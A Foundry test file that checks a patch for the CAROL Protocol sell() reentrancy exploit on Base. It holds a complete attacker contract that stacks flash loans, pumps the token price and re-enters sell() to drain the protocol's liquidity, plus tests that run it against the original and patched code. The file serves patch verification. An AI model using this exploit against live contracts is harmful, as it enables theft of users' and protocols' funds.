// SPDX-License-Identifier: UNLICENSED
pragma solidity 0.8.10;

import "forge-std/Test.sol";
import "./../interface.sol";

// Patch verification for the CAROL Protocol (Base, Nov 2023) sell() reentrancy.
//
// The fix (patch/fix.diff): sell() swaps the seller's CAROL for ETH to CAROLProtocol itself
// instead of to msg.sender, sizes and removes the balancing liquidity, and only then pays
// `ethAmount` to the seller (a full-gas call, as the router's own ETH payout was). No seller
// code runs between the swap and the getTokenLiquidity() read any more.
// The patched runtime in patch/runtime/<address>.hex is the patched source (patch/src/...)
// compiled with the on-chain contract's exact compiler settings, immutables carried over; it is
// built by crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM Playground
// runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2023-11-CAROLProtocol_exp --match-path test/CAROLProtocol_patch.sol -vv

interface ICAROLProtocolP {
    function buy(address upline, uint8 bondType) external payable;
    function sell(uint256 tokensAmount) external;
    function stake(uint8 bondIdx) external payable;
    function userBalance(address userAddress) external view returns (uint256 balance);
}

interface IKokonutP {
    function flashLoan(address borrower, uint256[] memory amounts, bytes memory data) external;
}

interface ISynapseETHPoolsP {
    function flashLoan(address receiver, address token, uint256 amount, bytes memory params) external;
}

ICAROLProtocolP constant CAROL_PROTOCOL = ICAROLProtocolP(0x26fe408BbD7A490fEB056DA8e2D1e007938E5685);
IWETH constant WETH_ = IWETH(payable(0x4200000000000000000000000000000000000006));
IERC20 constant CAROL_ = IERC20(0x4A0a76645941d8C7ba059940B3446228F0DB8972);
IERC20 constant CAROL_WETH_LP = IERC20(0x0C477c729816228AF3Cb4E014cbF9412aA080b86);
Uni_Router_V2 constant ROUTER = Uni_Router_V2(0x327Df1E6de05895d2ab08513aaDD9313Fe505d86);

/// The DeFiHackLabs attack from test/CAROLProtocol_exp.sol (which runs inline in the test
/// contract), moved into its own contract so it can run against both versions. prepare() is
/// the "prepare tx" (buy + stake), attack() the "attack tx" (flash-loan stack + reentrant sell).
/// attackFunded() runs the same hook() body with WETH the test deals instead of flash loans,
/// so the patched sell() can be measured on its own (nothing to repay, nothing reverts).
contract CAROLAttacker {
    ISynapseETHPoolsP private constant SynapseETHPools = ISynapseETHPoolsP(0x6223bD82010E2fB69F329933De20897e7a4C225f);
    IBalancerVault private constant BalancerVault = IBalancerVault(0xBA12222222228d8Ba445958a75a0704d566BF2C8);
    IKokonutP private constant Kokonut = IKokonutP(0x73c3A78E5FF0d216a50b11D51B262ca839FCfe17);
    Uni_Pair_V3 private constant WETH_USDbCV3 = Uni_Pair_V3(0x4C36388bE6F416A29C8d8Eee81C771cE6bE14B18);
    Uni_Pair_V2 private constant WETH_USDbCV2 = Uni_Pair_V2(0xB4885Bc63399BF5518b994c1d0C153334Ee579D0);

    bool withdrawingWETH;
    bool public sold;

    function prepare() external payable {
        CAROL_PROTOCOL.buy{value: 0.03 ether}(address(this), 0);
        CAROL_PROTOCOL.stake{value: 0.039 ether}(0);
    }

    function attack() external {
        SynapseETHPools.flashLoan(address(this), address(WETH_), WETH_.balanceOf(address(SynapseETHPools)), bytes(""));
        withdrawingWETH = true;
        WETH_.withdraw(WETH_.balanceOf(address(this)));
    }

    function attackFunded() external {
        _pumpSellDump();
        WETH_.deposit{value: address(this).balance}();
    }

    function executeOperation(address, address, uint256 amount, uint256 fee, bytes calldata) external {
        address[] memory tokens = new address[](1);
        tokens[0] = address(WETH_);
        uint256[] memory amounts = new uint256[](1);
        amounts[0] = WETH_.balanceOf(address(BalancerVault));
        BalancerVault.flashLoan(address(this), tokens, amounts, bytes(""));
        WETH_.transfer(address(SynapseETHPools), amount + fee);
    }

    function receiveFlashLoan(address[] memory, uint256[] memory amounts, uint256[] memory, bytes memory) external {
        uint256[] memory tokenAmounts = new uint256[](2);
        tokenAmounts[0] = 0;
        tokenAmounts[1] = WETH_.balanceOf(address(Kokonut));
        Kokonut.flashLoan(address(this), tokenAmounts, bytes(""));
        WETH_.transfer(msg.sender, amounts[0]);
    }

    function onFlashLoan(address, uint256[] calldata amounts, uint256[] calldata fees, bytes calldata) external {
        bytes memory data = abi.encode(uint256(WETH_.balanceOf(address(WETH_USDbCV3))));
        WETH_USDbCV3.flash(address(this), WETH_.balanceOf(address(WETH_USDbCV3)), 0, data);
        WETH_.transfer(address(Kokonut), amounts[1] + fees[1]);
    }

    function uniswapV3FlashCallback(uint256 fee0, uint256, bytes calldata data) external {
        uint256 repayAmount = abi.decode(data, (uint256));
        uint256 amount0Out = 3400e18 - (WETH_.balanceOf(address(this)));
        WETH_USDbCV2.swap(amount0Out, 0, address(this), abi.encodePacked(uint8(1)));
        WETH_.transfer(address(WETH_USDbCV3), repayAmount + fee0);
    }

    function hook(address, uint256 amount0, uint256, bytes calldata) external {
        _pumpSellDump();
        WETH_.deposit{value: address(this).balance}();
        uint256 feeAmt = amount0 * 30;
        uint256 amountToTransfer = (amount0 + feeAmt / 10_000) + 50e15;
        WETH_.transfer(address(WETH_USDbCV2), amountToTransfer);
    }

    function _pumpSellDump() internal {
        WETH_.approve(address(ROUTER), type(uint256).max);
        CAROL_.approve(address(ROUTER), type(uint256).max);
        _swap(address(WETH_), address(CAROL_), WETH_.balanceOf(address(this)));

        uint256 sellAmount = CAROL_PROTOCOL.userBalance(address(this));
        uint256 i;
        while (i < 1000) {
            (bool success,) = address(CAROL_PROTOCOL).call(abi.encodeWithSelector(ICAROLProtocolP.sell.selector, sellAmount));
            if (success) {
                sold = true;
                break;
            } else {
                sellAmount = sellAmount - sellAmount / 100;
                ++i;
            }
        }
        _swap(address(CAROL_), address(WETH_), CAROL_.balanceOf(address(this)));
    }

    // The re-entry: every ETH payout dumps 90% of the attacker's CAROL into the CAROL/WETH pair.
    receive() external payable {
        if (withdrawingWETH) return;
        uint256 amountIn = (CAROL_.balanceOf(address(this)) * 90) / 100;
        if (amountIn == 0) return;
        _swap(address(CAROL_), address(WETH_), amountIn);
    }

    function _swap(address from, address to, uint256 amount) internal {
        address[] memory path = new address[](2);
        path[0] = from;
        path[1] = to;
        ROUTER.swapExactTokensForTokens(amount, 0, path, address(this), block.timestamp + 4000);
    }
}

contract CAROLProtocolPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x26fe408bbd7a490feb056da8e2d1e007938e5685.hex";
    uint256 constant BOND_ETH = 0.069 ether; // buy 0.03 + stake 0.039, as in the PoC
    uint256 constant FUNDED_WETH = 3400 ether; // the attacker's working capital in the PoC

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8548", 7_246_080);
        vm.label(address(CAROL_PROTOCOL), "CAROLProtocol");
        vm.label(address(CAROL_WETH_LP), "CAROL/WETH pair");
    }

    function _applyPatch() internal {
        vm.etch(address(CAROL_PROTOCOL), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Same as the PoC: open the bond, then advance 33,719 blocks / 18h39m so userBalance() > 0.
    function _prepared() internal returns (CAROLAttacker attacker) {
        attacker = new CAROLAttacker{salt: bytes32(uint256(0xCA401))}();
        vm.deal(address(this), BOND_ETH);
        attacker.prepare{value: BOND_ETH}();
        _advance();
    }

    function _advance() internal {
        vm.roll(block.number + 33_719);
        vm.warp(block.timestamp + 18 hours + 39 minutes - 2 seconds);
    }

    function _lp() internal view returns (uint256) {
        return CAROL_WETH_LP.balanceOf(address(CAROL_PROTOCOL));
    }

    /// Control: on the original code the attack drains most of the protocol's LP.
    function test_vulnerable_exploitDrainsProtocolLiquidity() public {
        CAROLAttacker attacker = _prepared();
        uint256 lpBefore = _lp();
        attacker.attack();
        uint256 lpAfter = _lp();
        emit log_named_decimal_uint("vulnerable: attacker ETH after attack", address(attacker).balance, 18);
        emit log_named_decimal_uint("vulnerable: protocol LP before", lpBefore, 18);
        emit log_named_decimal_uint("vulnerable: protocol LP after", lpAfter, 18);
        assertGt(address(attacker).balance, 28 ether, "vulnerable: attacker profits > 28 ETH");
        assertLt(lpAfter, lpBefore / 2, "vulnerable: protocol loses more than half its LP");
    }

    /// The patched contract: the same attack reverts (it cannot repay its flash loans) and the
    /// protocol keeps its LP position.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        CAROLAttacker attacker = _prepared();
        uint256 lpBefore = _lp();
        (uint112 r0, uint112 r1,) = Uni_Pair_V2(address(CAROL_WETH_LP)).getReserves();

        vm.expectRevert(bytes(""));
        attacker.attack();

        emit log_named_decimal_uint("patched: attacker ETH after attack", address(attacker).balance, 18);
        emit log_named_decimal_uint("patched: protocol LP before", lpBefore, 18);
        emit log_named_decimal_uint("patched: protocol LP after", _lp(), 18);
        assertEq(_lp(), lpBefore, "patched: protocol LP untouched");
        (uint112 r0After, uint112 r1After,) = Uni_Pair_V2(address(CAROL_WETH_LP)).getReserves();
        assertEq(uint256(r0After), uint256(r0), "patched: pair WETH reserve unchanged");
        assertEq(uint256(r1After), uint256(r1), "patched: pair CAROL reserve unchanged");
        assertEq(address(attacker).balance, 0, "patched: attacker gains nothing");
    }

    /// The fix itself, without the flash-loan repayment in the way: an attacker that already
    /// holds the 3,400 WETH runs the same pump / sell / reentrant dump. The original code
    /// redeems most of the protocol's LP and pays the attacker ~31.7 WETH; the patched code
    /// redeems a ~1.3% slice and the attacker's gain shrinks to about 1 WETH.
    function test_patched_reentrantDumpNoLongerInflatesRedemption() public {
        uint256 snap = vm.snapshotState();

        // original code
        CAROLAttacker attacker = _prepared();
        deal(address(WETH_), address(attacker), FUNDED_WETH);
        uint256 lpBefore = _lp();
        attacker.attackFunded();
        uint256 vulnRedeemed = lpBefore - _lp();
        uint256 vulnEnd = WETH_.balanceOf(address(attacker));
        emit log_named_decimal_uint("original: LP redeemed by sell()", vulnRedeemed, 18);
        emit log_named_decimal_uint("original: attacker WETH end (from 3400)", vulnEnd, 18);
        assertGt(vulnEnd, FUNDED_WETH + 28 ether, "original: attacker profits");

        vm.revertToState(snap);

        // patched code
        _applyPatch();
        attacker = _prepared();
        deal(address(WETH_), address(attacker), FUNDED_WETH);
        lpBefore = _lp();
        attacker.attackFunded();
        assertTrue(attacker.sold(), "patched: sell() still succeeds");
        uint256 patchedRedeemed = lpBefore - _lp();
        uint256 patchedEnd = WETH_.balanceOf(address(attacker));
        emit log_named_decimal_uint("patched: protocol LP before", lpBefore, 18);
        emit log_named_decimal_uint("patched: LP redeemed by sell()", patchedRedeemed, 18);
        emit log_named_decimal_uint("patched: attacker WETH end (from 3400)", patchedEnd, 18);
        assertLt(patchedRedeemed * 100, lpBefore * 2, "patched: sell() redeems < 2% of the protocol LP");
        // The ~1 WETH left is the spot-price exposure of selling a bond into a pumped pool (write-up
        // remediation 4), not the reentrancy. It is less than the ~1.91 WETH fee of the PoC's
        // Uniswap V2 flash swap alone, so the real attack cannot repay its loans.
        assertLt(patchedEnd, FUNDED_WETH + 2 ether, "patched: no drain (gain < 2 WETH vs > 28 WETH)");
    }

    /// An honest seller (an EOA) gets exactly the same ETH, and the protocol removes exactly the
    /// same liquidity, on the patched code as on the original.
    function test_patched_honestSellUnchanged() public {
        address alice = makeAddr("alice");
        uint256 snap = vm.snapshotState();
        (uint256 ethOrig, uint256 lpOrig) = _honestSell(alice);
        vm.revertToState(snap);
        _applyPatch();
        (uint256 ethPatched, uint256 lpPatched) = _honestSell(alice);
        emit log_named_decimal_uint("original: alice ETH from sell()", ethOrig, 18);
        emit log_named_decimal_uint("patched:  alice ETH from sell()", ethPatched, 18);
        emit log_named_decimal_uint("patched:  LP removed by sell()", lpPatched, 18);
        assertGt(ethPatched, 0, "seller is paid");
        assertEq(ethPatched, ethOrig, "same payout as the original");
        assertEq(lpPatched, lpOrig, "same balancing liquidity as the original");
    }

    function _honestSell(address user) internal returns (uint256 ethReceived, uint256 lpRemoved) {
        vm.deal(user, BOND_ETH);
        vm.startPrank(user);
        CAROL_PROTOCOL.buy{value: 0.03 ether}(address(0), 0);
        CAROL_PROTOCOL.stake{value: 0.039 ether}(0);
        vm.stopPrank();
        _advance();
        uint256 amount = CAROL_PROTOCOL.userBalance(user);
        assertGt(amount, 0, "bond has accrued");
        uint256 ethBefore = user.balance;
        uint256 lpBefore = _lp();
        vm.prank(user);
        CAROL_PROTOCOL.sell(amount);
        ethReceived = user.balance - ethBefore;
        lpRemoved = lpBefore - _lp();
        assertEq(CAROL_PROTOCOL.userBalance(user), 0, "balance spent");
    }
}
